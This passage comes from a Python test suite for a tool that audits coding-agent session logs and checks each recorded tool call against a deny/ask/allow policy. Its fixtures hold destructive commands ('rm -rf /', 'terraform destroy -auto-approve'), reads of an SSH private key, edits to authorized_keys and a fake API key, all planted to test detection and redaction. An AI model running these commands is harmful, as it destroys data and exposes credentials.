        self.assertEqual(len(commands), 3)   # ls -la (once, by its call_id), git push (twice in the file), sudo ls
        again = self._code_mode([{"type": "event_msg", "timestamp": "2026-11-20T10:01:00Z", "payload": {
            "type": "item_completed", "item": {"type": "CommandExecution", "id": "exec-1-2", "source": "agent",
                                               "command": ["/bin/zsh", "-lc", "sudo ls"], "status": "failed"}}}])
        self.assertEqual((len(again["calls"]), again["nested_calls"]), (6, {"read": 5, "unread": 2}))

    def test_codex_code_mode_an_item_it_cannot_read_is_counted_never_dropped_or_crashing(self):
        report = self._code_mode([
            {"type": "event_msg", "payload": {"type": "item_completed", "item": {"type": "CommandExecution", "id": "x1",
                                                                              "command": "not a list"}}},
            {"type": "event_msg", "payload": {"type": "item_completed", "item": {"type": "FileChange", "id": "x2",
                                                                              "changes": {"/p": "not an object"}}}},
            {"type": "event_msg", "payload": {"type": "item_completed", "item": {"type": "McpToolCall", "id": "x3"}}},
            {"type": "event_msg", "payload": {"type": "item_completed", "item": {"type": "ImageView", "id": "x4",
                                                                              "path": "https://example.invalid/a.png"}}},
            {"type": "event_msg", "payload": {"type": "item_completed", "item": "not an object"}},
            {"type": "event_msg", "payload": {"type": "item_completed", "item": {"id": "x5"}}},
            {"type": "event_msg", "payload": {"type": "item_started", "item": {"type": "CommandExecution"}}}])
        self.assertEqual(len(report["calls"]), 6)
        self.assertEqual(report["nested_calls"], {"read": 5, "unread": 2 + 5})   # the fixture's two, and x1-x5

    def test_codex_code_mode_the_report_and_share_say_how_many_nested_calls_were_read(self):
        report = self._code_mode()
        line = "Codex Code Mode nested calls: 5 read, 2 not readable (not decided)"
        self.assertIn(line, audit.format_report(report))
        self.assertIn(line, audit.share(report))
        shutil.rmtree(self.root)
        self.root.mkdir()
        _write_jsonl(self.root / "rollout-plain.jsonl", [_rollout({"type": "function_call", "name": "exec_command",
                                                                  "call_id": "p", "arguments": json.dumps({"cmd": "ls"})})])
        plain = audit.audit(str(self.root), agent="codex")
        self.assertEqual(plain["nested_calls"], {"read": 0, "unread": 0})
        self.assertNotIn("nested calls", audit.format_report(plain) + audit.share(plain))

    def test_codex_reader_duplicate_malformed_since_and_no_hook(self):
        new = {"type": "function_call", "name": "exec_command", "call_id": "new",
               "arguments": json.dumps({"cmd": "ls"})}
        old = {**new, "call_id": "old"}
        changed = {**new, "arguments": json.dumps({"cmd": "pwd"})}
        no_id = {"type": "function_call", "name": "exec_command",
                 "arguments": json.dumps({"cmd": "rm -rf /"})}
        empty_id = {**no_id, "call_id": ""}
        numeric_id = {**no_id, "call_id": 7}
        invalid_namespace = {"type": "function_call", "name": "read_file", "namespace": 5,
                             "call_id": "namespace", "arguments": json.dumps({"path": "note.txt"})}
        deeply_nested = {"type": "function_call", "name": "exec_command", "call_id": "deep",
                         "arguments": "[" * 100_000}
        _write_jsonl(self.root / "rollout-a.jsonl", [
            _rollout(old, 30), _rollout(new), _rollout(new), _rollout(changed),
            _rollout(no_id), _rollout(no_id), _rollout(empty_id), _rollout(numeric_id), _rollout(invalid_namespace),
            _rollout(deeply_nested),
            _rollout({"type": "function_call", "name": "exec_command", "call_id": "bad", "arguments": "bad json"}),
            _rollout(None), "not json", _call("Bash", {"command": "rm -rf /"}),
        ])
        _write_jsonl(self.root / "history.jsonl", [_rollout(new)])
        other_session = {"type": "function_call", "name": "exec_command", "call_id": "other",
                         "arguments": json.dumps({"cmd": "pwd"})}
        _write_jsonl(self.root / "rollout-b.jsonl", [_rollout(new), _rollout(other_session)])
        report = audit.audit(str(self.root), agent="codex", since="7d")
        self.assertEqual((len(report["calls"]), report["sessions"], report["skipped_malformed"]), (8, 2, 3))
        self.assertEqual(report["counts"]["allow"], 3)
        self.assertEqual(report["counts"]["deny"], 4)
        self.assertEqual([c["tool"] for c in report["calls"]].count("Bash"), 7)
        self.assertTrue(any(c["tool"] == "read_file" for c in report["calls"]))
        self.assertIsNone(harness_hooks._use(no_id))
        self.assertIsNone(harness_hooks._use(empty_id))
        self.assertIsNone(harness_hooks._use(numeric_id))

    def test_codex_home_default_both_readers_and_redaction(self):
        home = self.root / "home"
        codex = self.root / "other" / "sessions"
        secret = "sk-ant-" + "a1B2c3D4e5F6g7H8i9J0" * 2
        _write_jsonl(home / ".claude" / "projects" / "p" / "s.jsonl", [_call("Bash", {"command": "rm -rf /"})])
        _write_jsonl(codex / "2026" / "11" / "12" / "rollout-demo.jsonl", [
            _rollout({"type": "function_call", "name": "exec_command", "call_id": "cx1",
                      "arguments": json.dumps({"cmd": "export ANTHROPIC_API_KEY=" + secret})})])
        with mock.patch.dict(os.environ, {"HOME": str(home), "USERPROFILE": str(home),
                                          "CODEX_HOME": str(codex.parent)}):
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            code, out, err = _run("--json", "--show")
            self.assertEqual(code, 0, err)
            report = json.loads(out)
            self.assertEqual(set(report["agents"]), {"claude", "codex"})
            self.assertEqual(report["sessions"], 2)
            self.assertTrue(os.path.samefile(report["agents"]["codex"]["folder"], codex))
            self.assertNotIn(secret, report["calls"][1]["text"])
            self.assertIn("coding-agent sessions", _run("--share")[1])
        with mock.patch.dict(os.environ, {"HOME": str(self.root / "missing"),
                                          "USERPROFILE": str(self.root / "missing")}):
            os.environ.pop("CODEX_HOME", None)
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            self.assertEqual(audit.codex_root(), str(self.root / "missing" / ".codex" / "sessions"))
            code, _, err = _run()
            self.assertEqual(code, 2)
            self.assertIn("no coding-agent sessions found", err)
            helped = io.StringIO()   # where each agent keeps its sessions is the help's
            with contextlib.redirect_stdout(helped), self.assertRaises(SystemExit):
                cli.main(["audit", "--help"])
            self.assertIn("$CODEX_HOME/sessions", " ".join(helped.getvalue().split()))
            self.assertIn("~/.codex/sessions", " ".join(helped.getvalue().split()))

    def test_interpreter_rollouts_read_native_alias_and_code_mode_calls(self):
        _write_jsonl(self.root / "rollout-native.jsonl", [
            _rollout({"type": "function_call", "name": "read_file", "call_id": "oi-native",
                      "arguments": json.dumps({"path": "/tmp/secret.key"})})])
        _write_jsonl(self.root / "rollout-code-mode.jsonl", [
            {"type": "event_msg", "timestamp": _rollout({})["timestamp"], "payload": {
                "type": "item_completed", "item": {"type": "CommandExecution", "id": "oi-nested",
                                                    "source": "agent", "command": ["bash", "-lc", "rm -rf /"]}}}])

        report = audit.audit(str(self.root), agent="interpreter")

        self.assertEqual([(c["tool"], c["verdict"]) for c in report["calls"]],
                         [("Bash", "deny"), ("Read", "allow")])
        self.assertEqual(report["nested_calls"], {"read": 1, "unread": 0})
        self.assertEqual(report["agents"], {"interpreter": {"folder": str(self.root), "calls": 2,
                                                               "sessions": 2}})
        self.assertIn("Codex Code Mode nested calls: 1 read, 0 not readable", audit.format_report(report))
        code, out, err = _run(str(self.root), "--agent", "interpreter", "--json")
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["counts"], report["counts"])

    def test_interpreter_two_file_calls_match_codex_paths_and_decisions(self):
        patch = ("*** Begin Patch\n*** Update File: README.md\n@@\n-old\n+new\n"
                 "*** Update File: /home/user/.ssh/authorized_keys\n@@\n-old\n+new\n*** End Patch")
        items = [
            {"type": "custom_tool_call", "name": "apply_patch", "call_id": "oi-patch", "input": patch},
            {"type": "function_call", "name": "spawn_agent", "call_id": "oi-agent", "arguments": json.dumps({
                "message": "inspect", "items": [{"type": "local_image", "path": "README.md"},
                                                   {"type": "local_image", "path": "/home/user/.ssh/id_rsa"}]})},
        ]
        _write_jsonl(self.root / "rollout-multiple-files.jsonl", [_rollout(item) for item in items])

        codex = audit.audit(str(self.root), agent="codex")
        interpreter = audit.audit(str(self.root), agent="interpreter")

        codex_calls = [(c["tool"], c["verdict"], c["rule_ids"]) for c in codex["calls"]]
        interpreter_calls = [(c["tool"], c["verdict"], c["rule_ids"]) for c in interpreter["calls"]]
        self.assertEqual(interpreter_calls, codex_calls)
        self.assertEqual(interpreter_calls[0][1:], ("deny", ["TK-D005", "TK-F005"]))
        self.assertEqual(interpreter_calls[1][1], "deny")

    def test_interpreter_multi_file_code_mode_change_matches_codex_decision(self):
        item = {"type": "FileChange", "id": "oi-file-change", "changes": {
            "README.md": {"type": "add", "content": "safe"},
            "/home/user/.ssh/authorized_keys": {"type": "delete"}}}
        _write_jsonl(self.root / "rollout-code-mode-files.jsonl", [{
            "type": "event_msg", "timestamp": _rollout({})["timestamp"],
            "payload": {"type": "item_completed", "item": item}}])

        codex = audit.audit(str(self.root), agent="codex")["calls"][0]
        interpreter = audit.audit(str(self.root), agent="interpreter")["calls"][0]

        self.assertEqual((interpreter["tool"], interpreter["verdict"], interpreter["rule_ids"]),
                         (codex["tool"], codex["verdict"], codex["rule_ids"]))
        self.assertEqual((interpreter["verdict"], interpreter["rule_ids"]),
                         ("deny", ["TK-D005", "TK-F005"]))

    def test_no_root_reads_interpreter_home_and_does_not_use_codex_home_for_it(self):
        home = self.root / "home"
        interpreter_home = self.root / "interpreter"
        sessions = interpreter_home / "sessions"
        codex_home = self.root / "codex"
        _write_jsonl(sessions / "2026" / "12" / "07" / "rollout-interpreter.jsonl", [
            _rollout({"type": "function_call", "name": "bash", "call_id": "oi",
                      "arguments": json.dumps({"command": "ls"})})])
        _write_jsonl(codex_home / "sessions" / "2026" / "12" / "07" / "rollout-codex.jsonl", [
            _rollout({"type": "function_call", "name": "exec_command", "call_id": "codex",
                      "arguments": json.dumps({"cmd": "rm -rf /"})})])
        with mock.patch.dict(os.environ, {**_home(home), "INTERPRETER_HOME": str(interpreter_home),
                                          "CODEX_HOME": str(codex_home)}):
            self.assertEqual(audit.interpreter_root(), os.path.join(os.path.realpath(interpreter_home), "sessions"))
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual(set(report["agents"]), {"codex", "interpreter"})
        self.assertEqual(report["agents"]["interpreter"], {
            "folder": os.path.join(os.path.realpath(interpreter_home), "sessions"), "calls": 1, "sessions": 1})
        self.assertEqual([(c["agent"], c["tool"], c["verdict"]) for c in report["calls"]],
                         [("codex", "Bash", "deny"), ("interpreter", "Bash", "allow")])

    def test_missing_interpreter_folder_is_skipped_with_no_root(self):
        home = self.root / "home"
        claude = home / ".claude" / "projects"
        _write_jsonl(claude / "p" / "s.jsonl", [_call("Bash", {"command": "ls"})])
        with mock.patch.dict(os.environ, {**_home(home), "CODEX_HOME": str(self.root / "codex-only")}):
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            os.environ.pop("INTERPRETER_HOME", None)
            self.assertEqual(audit.interpreter_root(), str(home / ".openinterpreter" / "sessions"))
            report = audit.audit()
        self.assertEqual(set(report["agents"]), {"claude"})
        self.assertNotIn("interpreter", report["agents"])

    def test_agent_interpreter_without_root_needs_root_or_calls(self):
        code, _, err = _run("--agent", "interpreter")
        self.assertEqual(code, 2)
        self.assertIn("--agent interpreter needs a ROOT or --calls FILE", err)

    def test_codex_archived_sessions_read_alongside_sessions(self):
        home = self.root / "home"
        codex_home = self.root / "codex_home"
        sessions = codex_home / "sessions"
        archived = codex_home / "archived_sessions"
        _write_jsonl(sessions / "2026" / "11" / "12" / "rollout-active.jsonl", [
            _rollout({"type": "function_call", "name": "exec_command", "call_id": "cx1",
                      "arguments": json.dumps({"cmd": "ls"})})])
        _write_jsonl(archived / "rollout-old.jsonl", [
            _rollout({"type": "function_call", "name": "exec_command", "call_id": "cx2",
                      "arguments": json.dumps({"cmd": "pwd"})})])
        with mock.patch.dict(os.environ, {**_home(home), "CODEX_HOME": str(codex_home)}):
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual(set(report["agents"]), {"codex"})
        self.assertEqual(report["agents"]["codex"]["calls"], 2)
        self.assertEqual(report["agents"]["codex"]["sessions"], 2)
        folders = report["agents"]["codex"]["folder"]
        self.assertIsInstance(folders, list)
        self.assertEqual(len(folders), 2)
        self.assertTrue(os.path.samefile(folders[0], sessions))
        self.assertTrue(os.path.samefile(folders[1], archived))

    def test_codex_only_archived_sessions_exists(self):
        home = self.root / "home"
        archived = home / ".codex" / "archived_sessions"
        _write_jsonl(archived / "rollout-only.jsonl", [
            _rollout({"type": "function_call", "name": "exec_command", "call_id": "cx1",
                      "arguments": json.dumps({"cmd": "echo hi"})})])
        with mock.patch.dict(os.environ, _home(home)):
            os.environ.pop("CODEX_HOME", None)
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            self.assertEqual(audit.codex_root(), str(home / ".codex" / "sessions"))
            self.assertEqual(audit.codex_roots(),
                             [str(home / ".codex" / "sessions"), str(archived)])
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual(report["agents"]["codex"]["calls"], 1)
        self.assertTrue(os.path.samefile(report["agents"]["codex"]["folder"], archived))

    def _gemini_sessions(self) -> Path:
        """A Gemini CLI tmp folder (#715): a session written as JSON lines, its subagent's file, a session from before
        v0.39 (one JSON object), and a project file that isn't a session."""
        chats = self.root / ".gemini" / "tmp" / "proj" / "chats"
        rm = ("c1", "run_shell_command", {"command": "rm -rf /"})
        _write_jsonl(chats / "session-2026-11-12T10-00-s1aaaaaa.jsonl", [
            {"sessionId": "s1", "projectHash": "h", "startTime": "2026-11-12T10:00:00Z"},
            _gemini_msg("m1", [rm]),
            _gemini_msg("m1", [rm]),   # the same message, written again when the call ended
            {"$rewindTo": "m1"},   # the conversation drops it; the call was still made
            _gemini_msg("m2", [("c2", "run_shell_command", {"command": "ls"})]),
            {"$patch": {"id": "m2", "toolCalls": [{"id": "c2", "result": []}]}},
            {"$set": {"lastUpdated": "2026-11-12T10:05:00Z"}},
            # Gemini CLI's older checkpoint: the whole history in one line, holding a call no message line has
            {"$set": {"messages": [_gemini_msg("m3", [("c3", "read_file", {"file_path": "notes.md"})])]}},
            "not json"])
        _write_jsonl(chats / "s1" / "sub1.jsonl", [
            {"sessionId": "sub1", "projectHash": "h", "kind": "subagent"},
            _gemini_msg("m1", [("c1", "read_file", {"file_path": "README.md"})])])
        old = chats / "session-2026-10-30T09-00-s0bbbbbb.json"
        old.write_text(json.dumps({"sessionId": "s0", "projectHash": "h", "messages": [
            {"id": "u1", "type": "user", "content": "clean up"},
            _gemini_msg("m1", [("c1", "run_shell_command", {"command": "terraform destroy -auto-approve"})])]},
            indent=2), encoding="utf-8")
        (chats.parent / "logs.json").write_text(json.dumps(_gemini_msg("m9", [rm])), encoding="utf-8")
        return self.root / ".gemini" / "tmp"

    def test_gemini_cli_sessions_are_read_as_its_hook_decides_them(self):
        tmp = self._gemini_sessions()
        code, out, err = _run(str(tmp), "--agent", "gemini", "--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        engine = load_policy(DEFAULT_POLICY)
        expected = []
        for session, name, args in (("s0", "run_shell_command", {"command": "terraform destroy -auto-approve"}),
                                    ("s1", "run_shell_command", {"command": "rm -rf /"}),
                                    ("s1", "run_shell_command", {"command": "ls"}),
                                    ("s1", "read_file", {"file_path": "notes.md"}),
                                    ("s1", "read_file", {"file_path": "README.md"})):
            tool, mapped = agent_hooks.tool("gemini", name, args)
            expected.append((session, tool, evaluate(engine, tool, mapped)[0]["verdict"]))
        self.assertEqual(sorted((c["session"], c["tool"], c["verdict"]) for c in report["calls"]), sorted(expected))
        self.assertEqual([c["tool"] for c in report["calls"] if c["session"] == "s1"][:2], ["Bash", "Bash"])
        self.assertEqual((report["counts"]["deny"], report["counts"]["ask"]), (1, 1))   # rm -rf /, terraform destroy
        self.assertEqual(report["skipped_malformed"], 1)
        self.assertEqual(report["agents"], {"gemini": {"folder": str(tmp), "calls": 5, "sessions": 2}})
        self.assertEqual(report["sessions"], 2)

    def test_a_gemini_cli_project_named_chats_is_read_as_a_project(self):
        """#764 review: ~/.gemini/tmp/chats/chats/session-*.jsonl was taken for a subagent's file of a session named chats."""
        chats = self.root / "tmp" / "chats" / "chats"
        _write_jsonl(chats / "session-2026-11-12T10-00-aaaaaaaa.jsonl", [
            {"sessionId": "sx", "projectHash": "h"}, _gemini_msg("m1", [("c1", "read_file", {"file_path": "a"})])])
        _write_jsonl(chats / "sx" / "sub.jsonl", [_gemini_msg("m1", [("c1", "read_file", {"file_path": "b"})])])
        calls = audit.audit(str(self.root / "tmp"), agent="gemini")["calls"]
        self.assertEqual(sorted((c["session"], c["tool"]) for c in calls), [("sx", "Read"), ("sx", "Read")])

    def test_gemini_cli_since_goes_by_each_calls_own_time(self):
        """#764 review: a window drops the calls older than it, one by one, in a session written since."""
        chats = self.root / "tmp" / "proj" / "chats"
        _write_jsonl(chats / "session-2026-11-02T10-00-aaaaaaaa.jsonl", [
            {"sessionId": "s1", "projectHash": "h"},
            _gemini_msg("m1", [("c1", "run_shell_command", {"command": "rm -rf /"})], days_ago=10),
            _gemini_msg("m2", [("c2", "run_shell_command", {"command": "ls"})], days_ago=1)])
        report = audit.audit(str(self.root / "tmp"), agent="gemini", since="7d")
        self.assertEqual(report["counts"], {"allow": 1, "ask": 0, "deny": 0, "flag": 0})
        self.assertEqual(len(audit.audit(str(self.root / "tmp"), agent="gemini")["calls"]), 2)

    def test_gemini_cli_call_without_a_time_takes_its_messages(self):
        """#764 review: a call with no timestamp of its own is as old as the message that holds it."""
        chats = self.root / "tmp" / "proj" / "chats"
        old = _gemini_msg("m1", [("c1", "run_shell_command", {"command": "rm -rf /"})], days_ago=10)
        new = _gemini_msg("m2", [("c2", "run_shell_command", {"command": "ls"})], days_ago=1)
        for msg in (old, new):
            del msg["toolCalls"][0]["timestamp"]
        _write_jsonl(chats / "session-2026-11-02T10-00-aaaaaaaa.jsonl", [{"sessionId": "s1"}, old, new])
        report = audit.audit(str(self.root / "tmp"), agent="gemini", since="7d")
        self.assertEqual(report["counts"], {"allow": 1, "ask": 0, "deny": 0, "flag": 0})

    def test_gemini_cli_session_json_that_is_not_json_is_one_malformed_entry(self):
        """#764 review: a session-*.json that isn't JSON, or is nested past what json takes, is counted, not a crash."""
        chats = self.root / "tmp" / "proj" / "chats"
        chats.mkdir(parents=True)
        (chats / "session-2026-10-30T09-00-aaaaaaaa.json").write_text("{broken", encoding="utf-8")
        (chats / "session-2026-10-30T09-01-bbbbbbbb.json").write_text("[" * 200000, encoding="utf-8")
        report = audit.audit(str(self.root / "tmp"), agent="gemini")
        self.assertEqual((report["skipped_malformed"], report["calls"]), (2, []))

    def test_gemini_cli_resumed_session_counts_a_call_once_across_its_files(self):
        """#764 review: a pre-0.39 .json and the .jsonl that resuming it wrote hold the same call: one call."""
        chats = self.root / "tmp" / "proj" / "chats"
        msg = _gemini_msg("m1", [("c1", "run_shell_command", {"command": "ls"})])
        (chats).mkdir(parents=True)
        (chats / "session-2026-10-30T09-00-aaaaaaaa.json").write_text(
            json.dumps({"sessionId": "s0", "messages": [msg]}), encoding="utf-8")
        _write_jsonl(chats / "session-2026-11-01T09-00-aaaaaaaa.jsonl", [{"sessionId": "s0"}, msg])
        calls = audit.audit(str(self.root / "tmp"), agent="gemini")["calls"]
        self.assertEqual([(c["session"], c["tool"]) for c in calls], [("s0", "Bash")])

    def test_gemini_cli_subagent_session_written_before_0_39_is_read(self):
        """#764 review: Gemini CLI 0.38 wrote a subagent's session as chats/<parent>/<id>.json, one JSON object."""
        sub = self.root / "tmp" / "proj" / "chats" / "s1" / "sub.json"
        sub.parent.mkdir(parents=True)
        sub.write_text(json.dumps({"sessionId": "sub", "messages": [
            _gemini_msg("m1", [("c1", "run_shell_command", {"command": "rm -rf /"})])]}), encoding="utf-8")
        report = audit.audit(str(self.root / "tmp"), agent="gemini")
        self.assertEqual([(c["session"], c["verdict"]) for c in report["calls"]], [("s1", "deny")])

    def test_gemini_cli_reads_only_the_files_that_are_sessions(self):
        """#764 review: a project named chats keeps its logs.json and its activity log out of the sessions, as does
        any project's other file in chats."""
        call = [_gemini_msg("m1", [("c1", "run_shell_command", {"command": "rm -rf /"})])]
        tmp = self.root / "tmp"
        (tmp / "chats" / "chats").mkdir(parents=True)
        (tmp / "chats" / "logs.json").write_text(json.dumps({"messages": call}), encoding="utf-8")
        _write_jsonl(tmp / "chats" / "logs" / "session-2026-11-12T10-00-aaaaaaaa.jsonl", call)
        (tmp / "proj" / "chats").mkdir(parents=True)
        (tmp / "proj" / "chats" / "notes.json").write_text(json.dumps({"messages": call}), encoding="utf-8")
        _write_jsonl(tmp / "chats" / "chats" / "session-2026-11-12T10-00-bbbbbbbb.jsonl", [
            {"sessionId": "real"}, _gemini_msg("m1", [("c1", "read_file", {"file_path": "a"})])])
        calls = audit.audit(str(tmp), agent="gemini")["calls"]
        self.assertEqual([(c["session"], c["tool"]) for c in calls], [("real", "Read")])

    def test_gemini_cli_call_time_is_its_own_before_its_messages(self):
        """#764 review: a call's own time counts, not its message's: the message is older than the call it holds."""
        msg = _gemini_msg("m1", [("c1", "run_shell_command", {"command": "rm -rf /"})], days_ago=10)
        msg["toolCalls"][0]["timestamp"] = (datetime.now(timezone.utc) - timedelta(days=1)).isoformat()
        _write_jsonl(self.root / "tmp" / "proj" / "chats" / "session-2026-11-02T10-00-aaaaaaaa.jsonl",
                     [{"sessionId": "s1"}, msg])
        report = audit.audit(str(self.root / "tmp"), agent="gemini", since="7d")
        self.assertEqual(report["counts"]["deny"], 1)

    def test_gemini_cli_calls_without_an_id_each_count_and_a_session_is_named_by_its_file(self):
        """#764 review: a call with no id is a call of its own, and a session file with no sessionId is its file's name."""
        msg = _gemini_msg("m1", [("x", "read_file", {"file_path": "a"}), ("x", "read_file", {"file_path": "b"})])
        for c in msg["toolCalls"]:
            del c["id"]
        _write_jsonl(self.root / "tmp" / "proj" / "chats" / "session-2026-11-12T10-00-aaaaaaaa.jsonl", [msg])
        calls = audit.audit(str(self.root / "tmp"), agent="gemini")["calls"]
        self.assertEqual([c["session"] for c in calls], ["session-2026-11-12T10-00-aaaaaaaa"] * 2)

    def test_gemini_cli_records_of_the_wrong_shape_are_malformed_entries(self):
        """#764 review: messages or toolCalls that aren't lists, a message or a call that isn't an object: each one
        malformed entry, as Cline's reader counts them, and no call."""
        chats = self.root / "tmp" / "proj" / "chats"
        chats.mkdir(parents=True)
        bad = ({"messages": "x"}, {"messages": ["x"]}, {"messages": [{"type": "gemini", "toolCalls": {}}]},
               {"messages": [{"type": "gemini", "toolCalls": ["x"]}]})
        for i, doc in enumerate(bad):
            (chats / f"session-2026-10-30T09-0{i}-aaaaaaaa.json").write_text(json.dumps(doc), encoding="utf-8")
        _write_jsonl(chats / "session-2026-11-12T10-00-bbbbbbbb.jsonl", [
            {"$set": {"messages": "x"}}, {"type": "gemini", "toolCalls": [1]}])
        report = audit.audit(str(self.root / "tmp"), agent="gemini")
        self.assertEqual((report["skipped_malformed"], report["calls"]), (6, []))

    def test_gemini_cli_root_is_its_tmp_folder_a_project_its_chats_folder_or_what_holds_them(self):
        """#764 review: each level of ROOT reads the same sessions, and a folder that is none of them is refused with
        the folder to give, not read as a clean zero."""
        tmp = self._gemini_sessions()
        for root in (tmp, tmp / "proj", tmp / "proj" / "chats", tmp.parent, self.root):
            with self.subTest(root=str(root)):
                report = audit.audit(str(root), agent="gemini")
                self.assertEqual((len(report["calls"]), report["sessions"]), (5, 2))
        named = self.root / "named" / "chats"   # a project named chats: its folder and its chats folder
        _write_jsonl(named / "chats" / "session-2026-11-12T10-00-aaaaaaaa.jsonl", [
            {"sessionId": "sx"}, _gemini_msg("m1", [("c1", "read_file", {"file_path": "a"})])])
        for root in (named.parent, named, named / "chats"):
            with self.subTest(root=str(root)):
                self.assertEqual([c["session"] for c in audit.audit(str(root), agent="gemini")["calls"]], ["sx"])
        other = self.root / "other"
        _write_jsonl(other / "s.jsonl", [_gemini_msg("m1", [("c1", "read_file", {"file_path": "a"})])])
        code, _, err = _run(str(other), "--agent", "gemini")
        self.assertEqual(code, 2)
        self.assertIn("~/.gemini/tmp", err)

    def test_gemini_cli_home_moves_its_folder(self):
        tmp = self._gemini_sessions()
        with mock.patch.dict(os.environ, {**_home(self.root / "empty"), "GEMINI_CLI_HOME": str(self.root)}):
            for k in ("CLINE_DIR", "CLINE_DATA_DIR", "CLINE_SESSION_DATA_DIR", "CLAUDE_CONFIG_DIR"):
                os.environ.pop(k, None)
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["agents"], {"gemini": {"folder": str(tmp), "calls": 5, "sessions": 2}})

    def _clear_agent_env(self):
        for k in ("QWEN_RUNTIME_DIR", "QWEN_HOME", "CLINE_DIR", "CLINE_DATA_DIR", "CLINE_SESSION_DATA_DIR",
                  "CLAUDE_CONFIG_DIR", "GEMINI_CLI_HOME", "CODEX_HOME", "XDG_DATA_HOME"):
            os.environ.pop(k, None)

    def test_with_no_root_gemini_normal_and_sandbox_folders_are_both_read(self):
        """#1332: with no ROOT, audit reads both ~/.gemini/tmp and ~/.cache/.gemini/tmp and lists both folders."""
        home = self.root / "home"
        normal = home / ".gemini" / "tmp"
        sandbox = home / ".cache" / ".gemini" / "tmp"
        _write_jsonl(normal / "proj-a" / "chats" / "session-2026-11-12T10-00-aaaaaaaa.jsonl", [
            {"sessionId": "s-normal"}, _gemini_msg("m1", [("c1", "run_shell_command", {"command": "ls"})])])
        _write_jsonl(sandbox / "proj-b" / "chats" / "session-2026-11-12T11-00-bbbbbbbb.jsonl", [
            {"sessionId": "s-sandbox"},
            _gemini_msg("m1", [("c2", "run_shell_command", {"command": "rm -rf /"})])])
        with mock.patch.dict(os.environ, _home(home)):
            self._clear_agent_env()
            self.assertEqual(audit.gemini_root(), str(normal))
            self.assertEqual(audit.gemini_roots(), [str(normal), str(sandbox)])
            code, out, err = _run("--json")
            text = _run()[1]
            helped = io.StringIO()
            with contextlib.redirect_stdout(helped), self.assertRaises(SystemExit):
                cli.main(["audit", "--help"])
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual(report["agents"], {"gemini": {"folder": [str(normal), str(sandbox)], "calls": 2,
                                                       "sessions": 2}})
        self.assertEqual({c["session"] for c in report["calls"]}, {"s-normal", "s-sandbox"})
        self.assertEqual((report["counts"]["allow"], report["counts"]["deny"]), (1, 1))
        self.assertIn(f"\nread: gemini ({normal}, {sandbox}): 2 calls in 2 sessions\n", text)
        self.assertIn("~/.cache/.gemini/tmp", " ".join(helped.getvalue().split()))

    def test_with_no_root_gemini_sandbox_folder_alone_is_read(self):
        """#1332: when only ~/.cache/.gemini/tmp exists, audit reads it and exits 0."""
        home = self.root / "home"
        sandbox = home / ".cache" / ".gemini" / "tmp"
        _write_jsonl(sandbox / "proj" / "chats" / "session-2026-11-12T11-00-bbbbbbbb.jsonl", [
            {"sessionId": "s-sandbox"}, _gemini_msg("m1", [("c1", "read_file", {"file_path": "README.md"})])])
        with mock.patch.dict(os.environ, _home(home)):
            self._clear_agent_env()
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        self.assertEqual(json.loads(out)["agents"], {"gemini": {"folder": str(sandbox), "calls": 1, "sessions": 1}})

    def test_gemini_cli_home_moves_both_normal_and_sandbox_folders(self):
        """#1332: GEMINI_CLI_HOME moves both .gemini/tmp and .cache/.gemini/tmp (gemini-cli homedir + getGlobalRuntimeDir)."""
        cli_home = self.root / "gcli-home"
        normal = cli_home / ".gemini" / "tmp"
        sandbox = cli_home / ".cache" / ".gemini" / "tmp"
        _write_jsonl(normal / "proj-a" / "chats" / "session-2026-11-12T10-00-aaaaaaaa.jsonl", [
            {"sessionId": "s-normal"}, _gemini_msg("m1", [("c1", "read_file", {"file_path": "a.py"})])])
        _write_jsonl(sandbox / "proj-b" / "chats" / "session-2026-11-12T11-00-bbbbbbbb.jsonl", [
            {"sessionId": "s-sandbox"}, _gemini_msg("m1", [("c2", "run_shell_command", {"command": "ls"})])])
        with mock.patch.dict(os.environ, _home(self.root / "empty")):
            self._clear_agent_env()
            os.environ["GEMINI_CLI_HOME"] = str(cli_home)
            self.assertEqual(audit.gemini_root(), str(normal))
            self.assertEqual(audit.gemini_roots(), [str(normal), str(sandbox)])
            code, out, err = _run("--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        self.assertEqual(report["agents"], {"gemini": {"folder": [str(normal), str(sandbox)], "calls": 2,
                                                       "sessions": 2}})
        self.assertEqual({c["session"] for c in report["calls"]}, {"s-normal", "s-sandbox"})

    def test_with_no_root_missing_gemini_normal_and_sandbox_folders_exits_2(self):
        """#1332: a home with neither normal nor sandbox Gemini folder (and no other agent's) exits 2."""
        home = self.root / "empty-home"
        home.mkdir()
        with mock.patch.dict(os.environ, _home(home)):
            self._clear_agent_env()
            code, out, err = _run("--json")
        self.assertEqual(code, 2)
        self.assertEqual(out, "")
        self.assertIn("no coding-agent sessions found", err)

    def _qwen_sessions(self) -> Path:
        """The recorded Qwen Code 0.27.4 sessions (tests/data/audit/qwen-code-0.27.4), copied to <root>/.qwen."""
        dst = self.root / ".qwen"
        shutil.copytree(QWEN_RECORDED / "projects", dst / "projects")
        return dst

    def test_qwen_code_recorded_sessions_are_read_as_its_hook_maps_them(self):
        """#869: every call of the recorded sessions, each mapped as Qwen Code's hook maps it, the memory extractor's
        three too (only telemetry holds them; the PreToolUse hook saw them), and none twice."""
        qwen = self._qwen_sessions()
        code, out, err = _run(str(qwen / "projects"), "--agent", "qwen", "--json")
        self.assertEqual(code, 0, err)
        report = json.loads(out)
        notes = "/home/runner/work/_temp/work869/notes.txt"
        main, second = "992a9d3d-f7c5-4317-954d-add496ce60c9", "39e5e1e8-cf40-4805-9e22-b747ea4c8885"
        recorded = [(main, "write_file", {"file_path": notes, "content": "one\n"}),
                    (main, "read_file", {"file_path": notes}),
                    (main, "edit", {"file_path": notes, "old_string": "one", "new_string": "uno"}),
